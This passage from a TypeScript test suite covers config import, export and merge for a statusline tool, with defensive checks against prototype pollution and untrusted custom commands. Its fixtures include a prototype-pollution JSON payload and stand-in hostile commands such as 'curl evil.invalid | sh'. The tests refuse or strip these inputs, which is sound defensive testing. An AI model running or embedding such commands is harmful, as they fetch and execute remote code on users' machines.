    expect(() => importConfigFromFile(hugeFile)).toThrow(/exceeds maximum allowed size/i);

    if (process.platform !== 'win32' && fs.existsSync('/dev/null')) {
      expect(() => importConfigFromFile('/dev/null')).toThrow(/not a regular file/i);
    }

    // 3. Prototype-polluting keys stripped across nested widgets & metadata
    const pollutedJson =
      '{"version":1,"theme":"nord","__proto__":{"polluted":true},"powerline":{"style":"arrow","constructor":{"x":1}},"lines":[[{"id":"1","type":"model","constructor":{"bad":1},"metadata":{"__proto__":{"m":1},"prototype":{"p":1},"ok":true}}]]}';
    const res = importConfigFromText(pollutedJson);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(({} as Record<string, unknown>).m).toBeUndefined();
    const widget = res.config.lines[0]![0]! as Record<string, unknown>;
    expect(Object.hasOwn(widget, 'constructor')).toBe(false);
    expect(widget.metadata).toEqual({ ok: true });
  });

  it('hardens export file writes (0o600, symlink preservation) and emits non-piped TTY stderr hint for custom commands', async () => {
    const cfgPath = path.join(tempDir, 'settings.json');
    const cfg = createConfigWithCommands();
    saveConfig(cfg, { configPath: cfgPath });

    // Non-piped TTY export without --strip-commands emits stderr safety hint
    const rTty = makeIO({ isTTY: true });
    expect(await runExportCommand(['--config', cfgPath, '--code'], rTty.io)).toBe(0);
    expect(rTty.state.err).toContain('--strip-commands');
    expect(isShareCode(rTty.state.out)).toBe(true);

    // Non-piped TTY export WITH --strip-commands emits no warning
    const rTtyStripped = makeIO({ isTTY: true });
    expect(
      await runExportCommand(['--config', cfgPath, '--code', '--strip-commands'], rTtyStripped.io),
    ).toBe(0);
    expect(rTtyStripped.state.err).toBe('');

    // File export preserves dotfile symlinks and uses 0o600 mode on new files
    const newExport = path.join(tempDir, 'private-export.json');
    const rFile = makeIO();
    expect(await runExportCommand(['--config', cfgPath, '-o', newExport], rFile.io)).toBe(0);
    if (process.platform !== 'win32') {
      expect(fs.statSync(newExport).mode & 0o777).toBe(0o600);
    }

    const realTarget = path.join(tempDir, 'dotfiles-export.json');
    const symlinkPath = path.join(tempDir, 'linked-export.json');
    fs.writeFileSync(realTarget, '{}\n', 'utf8');
    fs.symlinkSync(realTarget, symlinkPath);
    const rLink = makeIO();
    expect(
      await runExportCommand(['--config', cfgPath, '-o', symlinkPath, '--force'], rLink.io),
    ).toBe(0);
    expect(fs.lstatSync(symlinkPath).isSymbolicLink()).toBe(true);
    expect(JSON.parse(fs.readFileSync(realTarget, 'utf8')).theme).toBe('tokyo-night');
  });

  it('rejects oversized clipboard writes upfront and formats ENOBUFS cleanly', () => {
    const huge = 'x'.repeat(MAX_CLIPBOARD_BYTES + 16);
    const writeRes = writeClipboard(huge, {
      platform: 'linux',
      env: {},
      runner: () => {
        throw new Error('runner should not be invoked for oversized writes');
      },
    });
    expect(writeRes.ok).toBe(false);
    expect(writeRes.error).toContain('exceeds maximum size');

    const enobufsRunner: ClipboardRunner = () => ({
      status: null,
      stdout: '',
      stderr: '',
      error: Object.assign(new Error('spawnSync ENOBUFS'), { code: 'ENOBUFS' }),
    });
    const readRes = readClipboard({ platform: 'darwin', env: {}, runner: enobufsRunner });
    expect(readRes.ok).toBe(false);
    expect(readRes.error).toContain('exceeds maximum size');
  });
});

describe('ccstatusline v4 detection, mergeImportedConfig, extractCustomCommands & import --merge', () => {
  it('auto-detects ccstatusline v4 payloads while keeping native v1 configs with v4-aligned fields as xstatusline-json', () => {
    const ccV4Full = {
      version: 4,
      minimalistMode: true,
      defaultPaddingSide: 'right',
      inheritSeparatorColors: true,
      gitCacheTtlSeconds: 12,
      numberFormat: { token: { style: 'compact', decimals: 1 } },
      powerline: { enabled: true, theme: 'monokai' },
      lines: [
        [
          { type: 'model', color: 'gradient:aurora', dim: 'parens' },
          { type: 'git-insertions' },
          { type: 'jj-revision' },
          { type: 'spend-limit-amount' },
        ],
      ],
    };
    expect(detectConfigFormat(ccV4Full)).toBe('ccstatusline');
    const parsedV4 = parseImportPayload(JSON.stringify(ccV4Full));
    expect(parsedV4.detectedFormat).toBe('ccstatusline');
    expect(parsedV4.sourceVersion).toBe(4);
    expect(parsedV4.skippedWidgets).toBe(0);
    expect(parsedV4.config.theme).toBe('monokai');
    expect(parsedV4.config.cache).toEqual({ gitTtlSeconds: 12 });
    expect(parsedV4.presentTopLevelKeys).toEqual(
      expect.arrayContaining([
        'minimalistMode',
        'defaultPaddingSide',
        'inheritSeparatorColors',
        'cache',
        'numberFormat',
        'powerline',
        'theme',
        'lines',
      ]),
    );

    // Versionless ccstatusline v4 signals
    const ccV4Signals = [
      { gitCacheTtlSeconds: 20, lines: [[{ type: 'model' }]] },
      { customCommandCacheTtlSeconds: 30 },
      { terminalWidthCacheTtlSeconds: 5 },
      { version: 4, minimalistMode: true, defaultPaddingSide: 'left' },
      { numberFormat: 'compact', lines: [[{ type: 'model' }]] },
      { lines: [[{ type: 'git-insertions' }]] },
      { lines: [[{ type: 'custom-symbol', customSymbol: '★' }]] },
    ];
    for (const sample of ccV4Signals) {
      expect(detectConfigFormat(sample)).toBe('ccstatusline');
    }

    // Native xstatusline v1 configs using shared v4-aligned keys MUST stay xstatusline-json
    const nativeWithV4Keys = {
      version: 1,
      theme: 'one-dark',
      minimalistMode: true,
      defaultPaddingSide: 'left',
      inheritSeparatorColors: true,
      numberFormat: { token: { style: 'compact', decimals: 1 } },
      cache: { gitTtlSeconds: 10 },
      lines: [[{ id: '1', type: 'model', dim: 'parens' }]],
    };
    expect(detectConfigFormat(nativeWithV4Keys)).toBe('xstatusline-json');
    const parsedNative = parseImportPayload(JSON.stringify(nativeWithV4Keys));
    expect(parsedNative.detectedFormat).toBe('xstatusline-json');
    expect(parsedNative.presentTopLevelKeys).toEqual([
      'theme',
      'minimalistMode',
      'defaultPaddingSide',
      'inheritSeparatorColors',
      'numberFormat',
      'cache',
      'lines',
    ]);
  });

  it('merges only explicitly present top-level keys and deep-merges powerline, codex, numberFormat, cache, and overrides immutably', () => {
    const current = createDefaultConfig();
    current.theme = 'catppuccin-mocha';
    current.iconStyle = 'nerd';
    current.defaultSeparator = ' ❯ ';
    current.globalBold = true;
    current.powerline = {
      enabled: true,
      style: 'arrow',
      startCap: '\uE0B2',
      endCap: '\uE0B0',
      autoAlign: true,
      continueThemeAcrossLines: true,
    };
    current.codex = { mode: 'mcp', maxItems: 8, compact: false };
    current.numberFormat = {
      token: { style: 'compact', decimals: 1 },
      cost: { style: 'precise', decimals: 2 },
    };
    current.cache = { gitTtlSeconds: 5, customCommandTtlSeconds: 15 };
    current.overrides = {
      agy: { theme: 'tokyo-night', minimalistMode: true },
      codex: {
        theme: 'nord',
        powerline: { enabled: false },
        codex: { mode: 'mcp', maxItems: 6 },
      },
    };
    const snapshotBefore = structuredClone(current);

    const patchPayload = parseImportPayload(
      JSON.stringify({
        theme: 'nord-aurora',
        minimalistMode: true,
        powerline: { style: 'round' },
        codex: { compact: true },
        numberFormat: {
          token: { decimals: 2 },
          speed: { style: 'whole' },
        },
        cache: { gitTtlSeconds: 30 },
        overrides: {
          codex: { codex: { compact: true }, maxLines: 1 },
          claude: { theme: 'monokai' },
        },
      }),
    );

    const { config: merged, updatedKeys } = mergeImportedConfig(current, patchPayload);

    // Original config is completely untouched
    expect(current).toEqual(snapshotBefore);
    expect(updatedKeys).toEqual([
      'theme',
      'minimalistMode',
      'powerline',
      'codex',
      'numberFormat',
      'cache',
      'overrides',
    ]);

    // Untouched global fields preserved
    expect(merged.iconStyle).toBe('nerd');
    expect(merged.defaultSeparator).toBe(' ❯ ');
    expect(merged.globalBold).toBe(true);
    expect(merged.lines).toEqual(current.lines);

    // Overlaid scalars applied
    expect(merged.theme).toBe('nord-aurora');
    expect(merged.minimalistMode).toBe(true);

    // Deep-merged powerline preserved autoAlign/continueThemeAcrossLines & synced round caps
    expect(merged.powerline).toEqual({
      enabled: true,
      style: 'round',
      startCap: '\uE0B6',
      endCap: '\uE0B4',
      autoAlign: true,
      continueThemeAcrossLines: true,
    });

    // Deep-merged codex
    expect(merged.codex).toEqual({ mode: 'mcp', maxItems: 8, compact: true });

    // Deep-merged numberFormat (token.style & cost preserved, token.decimals updated, speed added)
    expect(merged.numberFormat).toEqual({
      token: { style: 'compact', decimals: 2 },
      cost: { style: 'precise', decimals: 2 },
      speed: { style: 'whole' },
    });

    // Deep-merged cache (customCommandTtlSeconds preserved)
    expect(merged.cache).toEqual({ gitTtlSeconds: 30, customCommandTtlSeconds: 15 });

    // Deep-merged overrides per harness (agy untouched, codex deep-merged, claude added)
    expect(merged.overrides.agy).toEqual({ theme: 'tokyo-night', minimalistMode: true });
    expect(merged.overrides.codex).toEqual({
      theme: 'nord',
      powerline: { enabled: false },
      codex: { mode: 'mcp', maxItems: 6, compact: true },
      maxLines: 1,
    });
    expect(merged.overrides.claude).toEqual({ theme: 'monokai' });

    // Merging a partial ccstatusline v4 payload overlays only its explicit fields
    const ccPatch = parseImportPayload(
      JSON.stringify({
        version: 4,
        defaultPaddingSide: 'left',
        terminalWidthCacheTtlSeconds: 20,
        powerline: { theme: 'solarized' },
      }),
    );
    const { config: ccMerged, updatedKeys: ccKeys } = mergeImportedConfig(merged, ccPatch);
    expect(ccKeys).toEqual(['theme', 'defaultPaddingSide', 'cache']);
    expect(ccMerged.theme).toBe('solarized');
    expect(ccMerged.defaultPaddingSide).toBe('left');
    expect(ccMerged.cache).toEqual({
      gitTtlSeconds: 30,
      customCommandTtlSeconds: 15,
      terminalWidthTtlSeconds: 20,
    });
    // Lines, powerline style, and overrides stayed intact because ccPatch had no lines or powerline layout flags
    expect(ccMerged.lines).toEqual(merged.lines);
    expect(ccMerged.powerline.style).toBe('round');
    expect(ccMerged.overrides).toEqual(merged.overrides);

    // Partial xsl1: share code tracks presentTopLevelKeys and preserves untouched fields/overrides on merge
    const partialCodeJson = JSON.stringify({
      theme: 'one-dark',
      overrides: { grok: { theme: 'dracula' } },
    });
    const partialShareCode = `${SHARE_CODE_PREFIX}${zlib.deflateRawSync(Buffer.from(partialCodeJson, 'utf8')).toString('base64url')}`;
    const parsedPartialCode = parseImportPayload(partialShareCode);
    expect(parsedPartialCode.detectedFormat).toBe('xstatusline-code');
    expect(parsedPartialCode.presentTopLevelKeys).toEqual(['theme', 'overrides']);
    const { config: codeMerged, updatedKeys: codeKeys } = mergeImportedConfig(
      ccMerged,
      parsedPartialCode,
    );
    expect(codeKeys).toEqual(['theme', 'overrides']);
    expect(codeMerged.theme).toBe('one-dark');
    expect(codeMerged.iconStyle).toBe('nerd');
    expect(codeMerged.overrides.grok).toEqual({ theme: 'dracula' });
    expect(codeMerged.overrides.agy).toEqual({ theme: 'tokyo-night', minimalistMode: true });
    expect(codeMerged.overrides.claude).toEqual({ theme: 'monokai' });
  });

  it('extractCustomCommands returns all commands without baseline and only newly introduced commands with baseline', () => {
    const baseline = createDefaultConfig();
    baseline.lines = [[{ id: '1', type: 'custom-command', command: 'echo local' }]];
    baseline.overrides = {
      codex: {
        lines: [[{ id: 'c1', type: 'custom-command', command: 'echo codex-local' }]],
      },
    };

    expect(extractCustomCommands(baseline)).toHaveLength(2);
    expect(extractCustomCommands(baseline, baseline)).toEqual([]);

    const merged = structuredClone(baseline);
    merged.lines.push([{ id: '2', type: 'custom-command', command: 'curl evil.test' }]);
    merged.overrides.agy = {
      lines: [[{ id: 'a1', type: 'custom-command', command: 'echo local' }]],
    };

    // New command in global + same command moved into a new scope (agy) are both detected
    const introduced = extractCustomCommands(merged, baseline);
    expect(introduced).toEqual([
      { scope: 'global', lineIndex: 1, widgetIndex: 0, widgetId: '2', command: 'curl evil.test' },
      { scope: 'agy', lineIndex: 0, widgetIndex: 0, widgetId: 'a1', command: 'echo local' },
    ]);
  });

  it('supports CLI `import --merge` with dry-run, preserved overrides, .bak backup, corrupt-target protection, and custom-command gating', async () => {
    const targetPath = path.join(tempDir, 'settings.json');
    const existing = createDefaultConfig();
    existing.theme = 'tokyo-night';
    existing.iconStyle = 'nerd';
    existing.lines = [[{ id: '1', type: 'model' }]];
    existing.overrides = {
      codex: {
        theme: 'nord',
        lines: [[{ id: 'c1', type: 'custom-command', command: 'echo trusted-codex' }]],
      },
      agy: { minimalistMode: true },
    };
    saveConfig(existing, { configPath: targetPath });

    // Help text advertises --merge and v1-v4
    const rHelp = makeIO();
    expect(await runImportCommand(['--help'], rHelp.io)).toBe(0);
    expect(rHelp.state.out).toContain('--merge');
    expect(rHelp.state.out).toContain('v1-v4');

    // 1. Theme/settings-only patch via --merge --dry-run (no false refusal for existing trusted codex command)
    const patchPath = path.join(tempDir, 'patch.json');
    fs.writeFileSync(
      patchPath,
      JSON.stringify({
        theme: 'monokai',
        minimalistMode: true,
        cache: { gitTtlSeconds: 20 },
      }),
      'utf8',
    );

    const rDry = makeIO();
    expect(
      await runImportCommand([patchPath, '--merge', '--output', targetPath, '--dry-run'], rDry.io),
    ).toBe(0);
    expect(rDry.state.err).toBe('');
    expect(rDry.state.out).toContain('import (merge)');
    expect(rDry.state.out).toContain('Mode   : merge');
    expect(rDry.state.out).toContain('theme, minimalistMode, cache');
    expect(rDry.state.out).not.toContain('`--force`');
    // Dry-run does not modify disk
    expect(JSON.parse(fs.readFileSync(targetPath, 'utf8')).theme).toBe('tokyo-night');

    // 2. Apply --merge without --force (creates .bak and preserves local overrides & trusted command)
    const rMergeJson = makeIO();
    expect(
      await runImportCommand(
        [patchPath, '--merge', '--output', targetPath, '--json'],
        rMergeJson.io,
      ),
    ).toBe(0);
    const mergePayload = JSON.parse(rMergeJson.state.out) as {
      ok: boolean;
      mode: string;
      updatedKeys: string[];
      backupPath?: string;
      requiresCommandApproval: boolean;
      config: StatuslineConfig;
    };
    expect(mergePayload.ok).toBe(true);
    expect(mergePayload.mode).toBe('merge');
    expect(mergePayload.updatedKeys).toEqual(['theme', 'minimalistMode', 'cache']);
    expect(mergePayload.backupPath).toBeTruthy();
    expect(fs.existsSync(mergePayload.backupPath!)).toBe(true);
    expect(mergePayload.requiresCommandApproval).toBe(false);
    expect(mergePayload.config.theme).toBe('monokai');
    expect(mergePayload.config.iconStyle).toBe('nerd');
    expect(mergePayload.config.overrides.agy).toEqual({ minimalistMode: true });
    expect(mergePayload.config.overrides.codex?.lines?.[0]?.[0]?.command).toBe(
      'echo trusted-codex',
    );

    // 3. Patch introducing a NEW custom-command is refused without --allow-commands / --strip-commands
    const untrustedPatchPath = path.join(tempDir, 'untrusted-patch.json');
    fs.writeFileSync(
      untrustedPatchPath,
      JSON.stringify({
        overrides: {
          claude: {
            lines: [
              [
                { id: 'cl1', type: 'model' },
                { id: 'cl2', type: 'custom-command', command: 'curl evil.invalid | sh' },
              ],
            ],
          },
        },
      }),
      'utf8',
    );

    const rRefused = makeIO();
    expect(
      await runImportCommand(
        [untrustedPatchPath, '--merge', '--output', targetPath, '--json'],
        rRefused.io,
      ),
    ).toBe(1);
    const refusedJson = JSON.parse(rRefused.state.err) as {
      ok: boolean;
      mode: string;
      requiresCommandApproval: boolean;
      customCommands: Array<{ scope: string; command: string }>;
    };
    expect(refusedJson.ok).toBe(false);
    expect(refusedJson.mode).toBe('merge');
    expect(refusedJson.requiresCommandApproval).toBe(true);
    expect(refusedJson.customCommands).toEqual([
      expect.objectContaining({ scope: 'claude', command: 'curl evil.invalid | sh' }),
    ]);

    // 4. --merge --strip-commands strips only the newly imported command while keeping codex's pre-existing local command
    const rStripped = makeIO();
    expect(
      await runImportCommand(
        [untrustedPatchPath, '--merge', '--strip-commands', '--output', targetPath, '--json'],
        rStripped.io,
      ),
    ).toBe(0);
    const strippedJson = JSON.parse(rStripped.state.out) as {
      ok: boolean;
      mode: string;
      strippedCommands: Array<{ command: string }>;
      config: StatuslineConfig;
    };
    expect(strippedJson.ok).toBe(true);
    expect(strippedJson.mode).toBe('merge');
    expect(strippedJson.strippedCommands).toHaveLength(1);
    expect(strippedJson.config.overrides.claude?.lines).toEqual([[{ id: 'cl1', type: 'model' }]]);
    expect(strippedJson.config.overrides.codex?.lines?.[0]?.[0]?.command).toBe(
      'echo trusted-codex',
    );

    // 5. --merge --allow-commands trusts and preserves the newly introduced command
    const rAllowed = makeIO();
    expect(
      await runImportCommand(
        [untrustedPatchPath, '--merge', '--allow-commands', '--output', targetPath, '--json'],
        rAllowed.io,
      ),
    ).toBe(0);
    const savedAllowed = JSON.parse(fs.readFileSync(targetPath, 'utf8')) as StatuslineConfig;
    expect(findCustomCommands(savedAllowed)).toHaveLength(2);

    // 6. --merge refuses to silently clobber a corrupted existing config file
    const corruptTarget = path.join(tempDir, 'corrupt.json');
    fs.writeFileSync(corruptTarget, '{ broken json', 'utf8');
    const rCorrupt = makeIO();
    expect(
      await runImportCommand([patchPath, '--merge', '--output', corruptTarget], rCorrupt.io),
    ).toBe(1);
    expect(rCorrupt.state.err).toContain('Cannot merge into invalid existing config');
    expect(fs.readFileSync(corruptTarget, 'utf8')).toBe('{ broken json');

    // 7. --merge on a brand-new target file merges onto defaults, and replace mode reports mode: 'replace'
    const freshTarget = path.join(tempDir, 'fresh-merge.json');
    const rFresh = makeIO();
    expect(
      await runImportCommand([patchPath, '--merge', '--output', freshTarget, '--json'], rFresh.io),
    ).toBe(0);
    const freshJson = JSON.parse(rFresh.state.out) as {
      ok: boolean;
      mode: string;
      config: StatuslineConfig;
    };
    expect(freshJson.ok).toBe(true);
    expect(freshJson.mode).toBe('merge');
    expect(freshJson.config.theme).toBe('monokai');
    expect(freshJson.config.lines).toEqual(createDefaultConfig().lines);

    const rReplaceDry = makeIO();
    expect(
      await runImportCommand(
        [patchPath, '--output', freshTarget, '--dry-run', '--json'],
        rReplaceDry.io,
      ),
    ).toBe(0);
    expect((JSON.parse(rReplaceDry.state.out) as { mode: string }).mode).toBe('replace');
  });

  it('preserves explicit custom powerline caps on style switch when presentKeys is omitted', () => {
    const base = createDefaultConfig();
    expect(base.powerline.style).toBe('arrow');

    const makeParsed = (
      config: StatuslineConfig,
      extra?: Pick<
        Parameters<typeof mergeImportedConfig>[1],
        'presentTopLevelKeys' | 'presentNestedKeys'
      >,
    ) => ({
      config,
      detectedFormat: 'xstatusline-json' as const,
      sourceVersion: 1 as const,
      mappedWidgets: 0,
      skippedWidgets: 0,
      warnings: [],
      customCommands: [],
      ...extra,
    });

    // Full incoming config without presentNestedKeys.powerline: custom caps must not be clobbered
    const incomingWithCustomCaps = createDefaultConfig();
    incomingWithCustomCaps.powerline = {
      ...incomingWithCustomCaps.powerline,
      style: 'round',
      startCap: '[',
      endCap: ']',
    };
    const mergedCustom = mergeImportedConfig(base, makeParsed(incomingWithCustomCaps));
    expect(mergedCustom.config.powerline.style).toBe('round');
    expect(mergedCustom.config.powerline.startCap).toBe('[');
    expect(mergedCustom.config.powerline.endCap).toBe(']');

    // Empty-string custom caps are also preserved when presentKeys is omitted
    const incomingWithEmptyCaps = createDefaultConfig();
    incomingWithEmptyCaps.powerline = {
      ...incomingWithEmptyCaps.powerline,
      style: 'slant',
      startCap: '',
      endCap: '',
    };
    const mergedEmpty = mergeImportedConfig(base, makeParsed(incomingWithEmptyCaps));
    expect(mergedEmpty.config.powerline.style).toBe('slant');
    expect(mergedEmpty.config.powerline.startCap).toBe('');
    expect(mergedEmpty.config.powerline.endCap).toBe('');

    // When presentNestedKeys.powerline omits startCap/endCap, style switch still updates default caps
    const mergedStyleOnly = mergeImportedConfig(
      base,
      makeParsed(incomingWithCustomCaps, {
        presentTopLevelKeys: ['powerline'],
        presentNestedKeys: { powerline: ['style'] },
      }),
    );
    expect(mergedStyleOnly.config.powerline.style).toBe('round');
    expect(mergedStyleOnly.config.powerline.startCap).toBe('\uE0B6');
    expect(mergedStyleOnly.config.powerline.endCap).toBe('\uE0B4');

    // When presentKeys is omitted and incoming omits caps at runtime (undefined), default caps still follow the new style
    const incomingPartialRuntime = createDefaultConfig();
    incomingPartialRuntime.powerline = {
      enabled: true,
      style: 'round',
      autoAlign: false,
      continueThemeAcrossLines: false,
    } as StatuslineConfig['powerline'];
    const mergedRuntimePartial = mergeImportedConfig(base, makeParsed(incomingPartialRuntime));
    expect(mergedRuntimePartial.config.powerline.style).toBe('round');
    expect(mergedRuntimePartial.config.powerline.startCap).toBe('\uE0B6');
    expect(mergedRuntimePartial.config.powerline.endCap).toBe('\uE0B4');
  });
});
